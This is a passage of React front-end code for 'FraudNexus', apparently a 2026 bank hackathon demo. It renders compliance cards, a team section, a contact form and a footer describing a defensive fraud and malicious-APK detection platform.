                    <p className="text-xs text-mutedText mt-1">Exposing strict alignment of our AI threat intelligence engine with Ministry of Finance and RBI security rules</p>
                  </div>

                  <div className="grid grid-cols-1 md:grid-cols-2 gap-8">
                    
                    {/* Compliance Card 1 */}
                    <div className="bg-slate-50 border border-slate-200 p-6 rounded-xl space-y-4">
                      <div className="flex items-center space-x-3">
                        <div className="w-10 h-10 bg-primary/10 rounded flex items-center justify-center">
                          <ShieldCheck className="w-5 h-5 text-primary" />
                        </div>
                        <h3 className="font-extrabold text-navy text-base">RBI Cyber Security Framework</h3>
                      </div>
                      <p className="text-xs text-mutedText leading-relaxed">
                        Maintains direct alignment with RBI guidelines regarding real-time baseline cybersecurity controls, mobile banking application patches, and mandatory device-level trojan security warning triggers.
                      </p>
                      <div className="inline-block bg-emerald-50 text-emerald-800 text-[10px] font-black border border-emerald-200 px-2 py-0.5 rounded uppercase">
                        Fully Compliant
                      </div>
                    </div>

                    {/* Compliance Card 2 */}
                    <div className="bg-slate-50 border border-slate-200 p-6 rounded-xl space-y-4">
                      <div className="flex items-center space-x-3">
                        <div className="w-10 h-10 bg-primary/10 rounded flex items-center justify-center">
                          <Network className="w-5 h-5 text-primary" />
                        </div>
                        <h3 className="font-extrabold text-navy text-base">I4C / CFCFRMS Integration</h3>
                      </div>
                      <p className="text-xs text-mutedText leading-relaxed">
                        Our dynamic mule tracking network maps flow conduits to enable prompt blocking of suspicious accounts. Fully compatible with I4C Citizen Cybercrime registry hashes for rapid security responses.
                      </p>
                      <div className="inline-block bg-emerald-50 text-emerald-800 text-[10px] font-black border border-emerald-200 px-2 py-0.5 rounded uppercase">
                        Integration Ready
                      </div>
                    </div>

                    {/* Compliance Card 3 */}
                    <div className="bg-slate-50 border border-slate-200 p-6 rounded-xl space-y-4">
                      <div className="flex items-center space-x-3">
                        <div className="w-10 h-10 bg-primary/10 rounded flex items-center justify-center">
                          <Lock className="w-5 h-5 text-primary" />
                        </div>
                        <h3 className="font-extrabold text-navy text-base">DPDP Act 2023 Compliance</h3>
                      </div>
                      <p className="text-xs text-mutedText leading-relaxed">
                        Ensures maximum customer data protection (Digital Personal Data Protection). Transaction param codes (`F1` to `F3924`) are anonymized to block access to personally identifiable information (PII) during model checks.
                      </p>
                      <div className="inline-block bg-emerald-50 text-emerald-800 text-[10px] font-black border border-emerald-200 px-2 py-0.5 rounded uppercase">
                        Anonymized pipeline
                      </div>
                    </div>

                    {/* Compliance Card 4 */}
                    <div className="bg-slate-50 border border-slate-200 p-6 rounded-xl space-y-4">
                      <div className="flex items-center space-x-3">
                        <div className="w-10 h-10 bg-primary/10 rounded flex items-center justify-center">
                          <Globe className="w-5 h-5 text-primary" />
                        </div>
                        <h3 className="font-extrabold text-navy text-base">Digital India Banking Standard</h3>
                      </div>
                      <p className="text-xs text-mutedText leading-relaxed">
                        Promotes secure retail UPI and mobile transfers by blocking unverified APK droppers, reducing chargebacks, and scaling confidence across rural, urban, and metro zones.
                      </p>
                      <div className="inline-block bg-emerald-50 text-emerald-800 text-[10px] font-black border border-emerald-200 px-2 py-0.5 rounded uppercase">
                        Trusted Framework
                      </div>
                    </div>

                  </div>
                </div>

              </div>
            )}

            {/* ==================== TEAM & CONTACT VIEW ==================== */}
            {activeTab === 'team' && (
              <div className="max-w-7xl mx-auto py-10 px-6 space-y-10 text-left">
                
                {/* Team Section */}
                <div className="bg-white rounded-xl shadow-sm border border-slate-200 p-6 space-y-6">
                  <div className="border-b border-slate-100 pb-4">
                    <h2 className="text-2xl font-black text-navy">Hackathon Development Team</h2>
                    <p className="text-xs text-mutedText mt-1">Exposing the innovators behind the FraudNexus framework for the BOI × IIT Hyderabad 2026 challenge</p>
                  </div>

                  <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-8">
                    
                    {/* Team Member 1 */}
                    <div className="bg-slate-50 border border-slate-200 rounded-xl p-5 text-center space-y-3 hover:border-orange hover:shadow-sm transition-all duration-300">
                      <div className="w-20 h-20 bg-primary/20 rounded-full flex items-center justify-center mx-auto text-xl font-bold text-primary">
                        IP
                      </div>
                      <div>
                        <h4 className="font-extrabold text-navy text-base">Ishan Pathak</h4>
                        <div className="text-[10px] uppercase font-black tracking-wider text-orange mt-0.5">Team Lead & AI Engineer</div>
                      </div>
                      <p className="text-[11px] text-mutedText leading-relaxed font-medium">
                        Specialize in pre-processing dataset pipelines, feature correlation rankings, and custom XGBoost/Random Forest classification models.
                      </p>
                    </div>

                    {/* Team Member 2 */}
                    <div className="bg-slate-50 border border-slate-200 rounded-xl p-5 text-center space-y-3 hover:border-orange hover:shadow-sm transition-all duration-300">
                      <div className="w-20 h-20 bg-primary/20 rounded-full flex items-center justify-center mx-auto text-xl font-bold text-primary">
                        SM
                      </div>
                      <div>
                        <h4 className="font-extrabold text-navy text-base">Srinivas Murthy</h4>
                        <div className="text-[10px] uppercase font-black tracking-wider text-orange mt-0.5">Full Stack Developer</div>
                      </div>
                      <p className="text-[11px] text-mutedText leading-relaxed font-medium">
                        Focused on building responsive React architectures, integrating Recharts dashboards, and designing dynamic SVG fund flow charts.
                      </p>
                    </div>

                    {/* Team Member 3 */}
                    <div className="bg-slate-50 border border-slate-200 rounded-xl p-5 text-center space-y-3 hover:border-orange hover:shadow-sm transition-all duration-300">
                      <div className="w-20 h-20 bg-primary/20 rounded-full flex items-center justify-center mx-auto text-xl font-bold text-primary">
                        AA
                      </div>
                      <div>
                        <h4 className="font-extrabold text-navy text-base">Aditya Anup</h4>
                        <div className="text-[10px] uppercase font-black tracking-wider text-orange mt-0.5">Cybersecurity Researcher</div>
                      </div>
                      <p className="text-[11px] text-mutedText leading-relaxed font-medium">
                        Responsible for APK static decompilation signatures, BIND_ACCESSIBILITY_SERVICE threat logs, and overlay hook simulations.
                      </p>
                    </div>

                    {/* Team Member 4 */}
                    <div className="bg-slate-50 border border-slate-200 rounded-xl p-5 text-center space-y-3 hover:border-orange hover:shadow-sm transition-all duration-300">
                      <div className="w-20 h-20 bg-primary/20 rounded-full flex items-center justify-center mx-auto text-xl font-bold text-primary">
                        KR
                      </div>
                      <div>
                        <h4 className="font-extrabold text-navy text-base">Karthik Rao</h4>
                        <div className="text-[10px] uppercase font-black tracking-wider text-orange mt-0.5">Database Architect</div>
                      </div>
                      <p className="text-[11px] text-mutedText leading-relaxed font-medium">
                        Focused on structuring SQLite dataset records, optimizing FastAPI endpoint queries, and verifying data flows for presentations.
                      </p>
                    </div>

                  </div>
                </div>

                {/* Feedback / Contact Desk */}
                <div className="bg-white rounded-xl shadow-sm border border-slate-200 p-6 space-y-6">
                  <div className="border-b border-slate-100 pb-3">
                    <h3 className="text-lg font-black text-navy flex items-center">
                      <Mail className="w-5 h-5 text-orange mr-2" />
                      <span>Contact FraudNexus Operations Desk</span>
                    </h3>
                    <p className="text-xs text-mutedText">Submit queries, feedback, or schedule a technical platform walkthrough</p>
                  </div>

                  <div className="grid grid-cols-1 md:grid-cols-2 gap-6">
                    <div className="space-y-4">
                      <div className="grid grid-cols-2 gap-4">
                        <div className="space-y-1">
                          <label className="text-[10px] font-black uppercase text-navy">Full Name</label>
                          <input type="text" placeholder="e.g. BOI Officer" className="w-full text-xs font-semibold p-2.5 rounded border border-slate-300 focus:border-primary focus:outline-none" />
                        </div>
                        <div className="space-y-1">
                          <label className="text-[10px] font-black uppercase text-navy">Corporate Email</label>
                          <input type="email" placeholder="officer@boi.co.in" className="w-full text-xs font-semibold p-2.5 rounded border border-slate-300 focus:border-primary focus:outline-none" />
                        </div>
                      </div>
                      <div className="space-y-1">
                        <label className="text-[10px] font-black uppercase text-navy">Subject Message</label>
                        <textarea rows="3" placeholder="Enter details..." className="w-full text-xs font-semibold p-2.5 rounded border border-slate-300 focus:border-primary focus:outline-none" />
                      </div>
                      <button type="button" onClick={() => alert("Message queued successfully for hackathon demo feedback.")} className="bg-primary hover:bg-primary/95 text-white font-extrabold px-6 py-2.5 rounded text-xs shadow-md transition-all">
                        Submit Request
                      </button>
                    </div>

                    <div className="bg-slate-50 border border-slate-200 p-5 rounded-lg text-xs space-y-3 leading-relaxed">
                      <h4 className="font-extrabold text-navy">Hackathon Partnership Notes:</h4>
                      <p className="text-mutedText">
                        FraudNexus is built as a production-grade cyber-threat analytics system, specifically prepared for the 2026 hackathon. We remain committed to helping financial institutions leverage AI pipelines to intercept mobile banking scams and secure accounts.
                      </p>
                      <div className="font-bold text-navy">
                        <div>BOI operations coordination: info@fraudnexus.net.in</div>
                        <div className="mt-1">IIT Hyderabad campus center: room-cyber302@iith.ac.in</div>
                      </div>
                    </div>
                  </div>
                </div>

              </div>
            )}

          </motion.div>
        </AnimatePresence>
      </main>

      {/* ==================== FOOTER ==================== */}
      <footer className="bg-navy text-white border-t-2 border-orange py-10 px-6 mt-12 shadow-inner">
        <div className="max-w-7xl mx-auto grid grid-cols-1 md:grid-cols-3 gap-8 text-left text-xs font-semibold">
          
          {/* Logo and info */}
          <div className="space-y-3">
            <span className="font-black text-lg tracking-tight text-white">Fraud<span className="text-orange">Nexus</span></span>
            <p className="text-gray-400 font-normal leading-relaxed">
              An AI-Powered Cyber Fraud Intelligence Platform engineered to secure core digital banking, sandbox malicious APK mobile binaries, and track credit-laundering conduit loops.
            </p>
          </div>

          {/* Links */}
          <div className="space-y-3">
            <h4 className="text-sm font-extrabold text-orange uppercase tracking-wider">Collaborative Host Details</h4>
            <div className="space-y-1.5 text-gray-300 font-normal">
              <div>Bank of India (BOI) net banking security divisions</div>
              <div>IIT Hyderabad Department of Computer Science & Cybersecurity</div>
              <div>Ministry of Finance Cybercrime Prevention wing</div>
            </div>
          </div>

          {/* Copyright */}
          <div className="space-y-3 flex flex-col justify-between">
            <div>
              <h4 className="text-sm font-extrabold text-orange uppercase tracking-wider">Operational Registry</h4>
              <p className="text-gray-400 font-normal mt-1">Version 1.0.0 (Demo Mode Active). Compliant with RBI Rules, DPDP Act 2023, and jamtara/I4C portals.</p>
            </div>
            <div className="text-gray-500 font-normal text-[11px] pt-4 border-t border-white/5">
              &copy; 2026 FraudNexus Platform. All rights reserved. Prepared for PSB Hackathon 2026 presentation.
            </div>
          </div>

        </div>
      </footer>

    </div>
  );
}

export default App;
